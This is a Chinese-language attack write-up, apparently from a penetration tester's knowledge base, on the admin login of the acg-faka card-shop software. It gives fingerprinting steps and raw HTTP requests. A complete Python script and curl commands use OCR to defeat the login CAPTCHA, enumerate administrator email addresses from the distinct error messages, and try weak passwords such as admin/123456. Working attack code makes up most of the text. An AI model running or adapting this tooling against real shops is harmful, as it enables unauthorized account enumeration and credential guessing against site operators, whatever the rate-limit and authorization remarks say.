# acg-faka（异次元发卡）后台登录验证码 OCR 绕过 + 管理员邮箱枚举

## 0. 指纹（先确认是 acg-faka）
- Cookie 对：`ACG-SHOP` + `ACG_CSP`（均 HttpOnly / SameSite=Lax）
- 后台入口 `/admin/` → 302 到 `/admin/authentication/login`
- 登录页 title「登录 - &lt;站点名&gt;」，**表单无 action 属性**，真实端点在
  `/assets/admin/controller/auth/login.js` 里的 `url: "/admin/api/authentication/login"`
- 表单字段：`input[name=username]`(type=email) / `input[name=password]`(type=password) / `input[name=captcha]`
- 验证码图：`/user/captcha/image?action=adminLogin`，`image/png`，**50x24 RGBA 约 1.5KB**，`Cache-Control: no-store`
- 别混淆：用户侧 `/user/api/*` 是另一套入口（见 kb 条目 acg-faka 免登录用户 API），本条只讲后台登录口

## 1. 前置条件
- 无需登录态（登出状态即可）
- python3 + requests + ddddocr（`pip install ddddocr`）
- **必须直连**：`requests.Session().trust_env=False` 或 `curl --noproxy '*'`。
  该站在 Cloudflare 之后，可直连；走平台 mitm 代理会出现 TLS 握手异常/证书报错，被误判成"接口不存在"（最常见假阴性）。
- 配额自律：同入口 ≤50 次 / 5 分钟，串行间隔 ≥5s，不要跑字典文件、不要并发。

## 2. 三态判据（核心）

| 请求 | 响应 | 含义 |
|---|---|---|
| 错码 `captcha=0000` | `{"code":0,"msg":"验证码错误"}` | 负面对照：服务端**真校验**验证码 |
| OCR 值 + 不存在的账号 | `{"code":0,"msg":"该邮箱不存在"}` | 验证码**已通过**，进入账号校验分支 → 绕过成立 |
| OCR 值 + 存在的账号 | `{"code":0,"msg":"密码错误"}` 之类 / `code:42001` 需 TOTP | 账号存在性被区分 → 枚举成立 |

注意 `code` 恒为 0，**判据全部落在 `msg` 上**，不要看 code。

## 3. 逐步请求（原始形态）

### 3.1 后台入口
```
GET /admin/ HTTP/2
Host: <TARGET>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
→ 302  Location: /admin/authentication/login
```

### 3.2 取验证码（关键：与提交共用同一个 cookie jar）
```
GET /user/captcha/image?action=adminLogin HTTP/2
Host: <TARGET>
Referer: https://<TARGET>/admin/authentication/login
→ 200  Content-Type: image/png  ~1.5KB  50x24 RGBA
  Set-Cookie: ACG-SHOP=<51 位会话>; path=/; secure; HttpOnly; SameSite=Lax
  Set-Cookie: ACG_CSP=<32 位 hex>; ...
```
**取图会刷新 ACG-SHOP**，所以"取图"和"提交"必须在同一 Session 里；换 jar 或换 Session 提交 → 恒回「验证码错误」。这是最常见的失败原因。

### 3.3 阴性对照
```
POST /admin/api/authentication/login HTTP/2
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Referer: https://<TARGET>/admin/authentication/login
Cookie: ACG-SHOP=<同一会话>

username=admin@example.com&password=admin&captcha=0000
→ 200 {"code":0,"msg":"验证码错误"}
```

### 3.4 提交 OCR 值
```
POST /admin/api/authentication/login HTTP/2
（同上头与 Cookie，仅换 captcha）

username=admin@example.com&password=123456&captcha=9829
→ 200 {"code":0,"msg":"该邮箱不存在"}
```

### 3.5 枚举
换邮箱重复 3.2 + 3.4。实测三个不同邮箱、四个不同 OCR 码，验证码通过后均稳定返回同一句可区分的 msg。

## 4. OCR 实操细节（决定成败）
- 图是 50x24 的四位数字、无干扰线，ddddocr 直接 `classification(bytes)` 即可。
- **命中率约 6 成（实测 3/5）**，不是百发百中：
  `2653` 失败 / `车241` 失败（混入中文） / `9829` 通过 / `4386` 通过 / `0806` 通过。
- 因此脚本要循环「重取图 → 识别 → 提交 → 若 msg 仍是『验证码错误』则重来」，单账号最多重试 5~6 次。
- 识别结果做数字白名单过滤（`re.sub(r"\D","",s)`），空或长度≠4 直接重取，不要浪费提交次数。
- 每次重取图都会换新 ACG-SHOP，务必在同一 Session 内完成，否则永远过不了。

## 5. 扩展面（同站点观察到，未单独实测）
- `login.js` 用 `fieldOf(msg)` 把错误分别定位到 `password` / `code` 字段，说明前端已知的错误分支至少还有「密码错误」「需要 TOTP」等；
- 口令正确但需二次验证时返回 `code: 42001`，可据此判"账号+口令均正确、只差 TOTP"，是比「密码错误」更强的信号。

## 6. 复现脚本（已在本机 py_compile + --help 通过；同目录另有同名 .py 落盘）

```python
#!/usr/bin/env python3
# acg-faka（异次元发卡）后台登录：ddddocr 过图形验证码 + 管理员邮箱存在性枚举
# 依赖: pip install requests ddddocr
# 用法:
#   python3 acgfaka_admin_captcha_ocr_enum.py --host https://<TARGET> \
#       --users users.txt --passes admin,123456 --delay 5 --max-try 6
# 纪律: 单入口 <=50 次/5 分钟，串行 >=5s，只用少量手工常见口令，禁止字典/并发。
#
# 判据（全部落在 msg 上，code 恒为 0）:
#   错码 0000          -> {"code":0,"msg":"验证码错误"}   = 阴性对照，服务端真校验
#   OCR 值 + 不存在账号 -> {"code":0,"msg":"该邮箱不存在"} = 验证码已过，绕过成立
#   OCR 值 + 存在账号   -> "密码错误" / code 42001(需 TOTP) = 账号存在，枚举成立
import argparse
import json
import re
import sys
import time

import requests

try:
    import ddddocr
except ImportError:
    sys.exit("pip install ddddocr")

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
CAP_URL = "/user/captcha/image?action=adminLogin"
LOGIN_URL = "/admin/api/authentication/login"
LOGIN_PAGE = "/admin/authentication/login"
ENC = json.JSONEncoder(ensure_ascii=False, indent=1)
ENC_FLAT = json.JSONEncoder(ensure_ascii=False)


def new_session(base):
    s = requests.Session()
    s.trust_env = False          # 必须: 直连，绕开 HTTP(S)_PROXY
    s.headers.update({
        "User-Agent": UA,
        "Referer": base + LOGIN_PAGE,
        "Origin": base,
        "X-Requested-With": "XMLHttpRequest",
        "Accept": "application/json, text/plain, */*",
    })
    return s


def get_captcha(sess, base, ocr, tries=3):
    """同一 Session 内取图+识别; 只接受纯 4 位数字"""
    for _ in range(tries):
        r = sess.get(base + CAP_URL, timeout=20)
        if r.status_code != 200 or len(r.content) < 200:
            time.sleep(1)
            continue
        code = ocr.classification(r.content)
        code = re.sub(r"\D", "", code or "")
        if len(code) == 4:
            return code
    return None


def attempt(sess, base, ocr, user, pwd, delay, max_try):
    """返回第一条非『验证码错误』的响应 = 验证码已被服务端接受"""
    last = None
    for i in range(max_try):
        code = get_captcha(sess, base, ocr)
        if code is None:
            time.sleep(delay)
            continue
        time.sleep(delay)
        r = sess.post(base + LOGIN_URL,
                      data={"username": user, "password": pwd, "captcha": code},
                      timeout=20, allow_redirects=False)
        try:
            body = r.json()
        except Exception:
            body = {"raw": r.text[:200]}
        last = {"user": user, "pass": pwd, "ocr": code,
                "status": r.status_code, "body": body, "try": i + 1}
        print(ENC_FLAT.encode(last), flush=True)
        msg = (body or {}).get("msg", "")
        if "验证码错误" not in str(msg):
            return last
        time.sleep(delay)
    return last or {"user": user, "body": {"msg": "captcha never accepted"}}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="https://target (无尾斜杠)")
    ap.add_argument("--users", required=True, help="邮箱列表文件, 一行一个")
    ap.add_argument("--passes", default="admin,123456",
                    help="逗号分隔口令候选 (仅弱凭据验证, 勿用字典)")
    ap.add_argument("--delay", type=float, default=5.0, help="每步间隔秒")
    ap.add_argument("--max-try", type=int, default=6, help="单账号验证码重试上限")
    ap.add_argument("--out", default="acgfaka_admin_result.json")
    a = ap.parse_args()
    base = a.host.rstrip("/")
    ocr = ddddocr.DdddOcr(show_ad=False)
    users = [x.strip() for x in open(a.users) if x.strip()]
    result = []

    # 0) 入口存活
    s0 = new_session(base)
    r = s0.get(base + "/admin/", timeout=20, allow_redirects=False)
    print("[entry] /admin/ -> %s %s" % (r.status_code, r.headers.get("Location", "")))

    # 1) 阴性对照: 错码必须被拒
    s1 = new_session(base)
    s1.get(base + CAP_URL, timeout=20)          # 先建会话
    r = s1.post(base + LOGIN_URL,
                data={"username": users[0], "password": "admin", "captcha": "0000"},
                timeout=20)
    print("[control] captcha=0000 -> %s %s" % (r.status_code, r.text[:120]))
    time.sleep(a.delay)

    # 2) 逐账号: 验证码通过后记录 msg（该 msg 即账号存在性判据）
    for u in users:
        for p in a.passes.split(","):
            s = new_session(base)
            rec = attempt(s, base, ocr, u, p.strip(), a.delay, a.max_try)
            result.append(rec)
            time.sleep(a.delay)
    with open(a.out, "w", encoding="utf-8") as f:
        f.write(ENC.encode(result))
    print("[done] -> %s" % a.out)


if __name__ == "__main__":
    main()
```

手工等价三步（无脚本时）：
```bash
H=https://<TARGET>
curl -sS --noproxy '*' -c cj.txt -o cap.png "$H/user/captcha/image?action=adminLogin"
CODE=$(python3 -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('cap.png','rb').read()))")
curl -sS --noproxy '*' -b cj.txt -H 'X-Requested-With: XMLHttpRequest' \
  --data "username=admin@example.com&password=123456&captcha=$CODE" \
  "$H/admin/api/authentication/login"
```

## 7. 未突破的边界（如实记录，别据此高估）
- 仅用 3 组手工常见口令 × 3 个候选邮箱（admin/admin、admin/123456、admin/password）**均未命中**，
  弱凭据验证本身**未被证实**；本条的成立点只有「验证码可绕过」+「账号枚举」两项。
- 枚举到的地址需另走授权范围内的弱凭据验证，仍受 ≤50 次/5 分钟 限制。
- 本条不涉及任何拿会话/拿服务器权限的结论，别把它当成后台已攻破。

## 8. 证伪条件
- 若同样流程下 OCR 值始终被回「验证码错误」、无法进入口令校验分支 → 绕过不成立
  （多半是没共用 cookie jar，先排查这个）；
- 若不同邮箱在验证码通过后返回完全相同的 msg → 枚举不成立。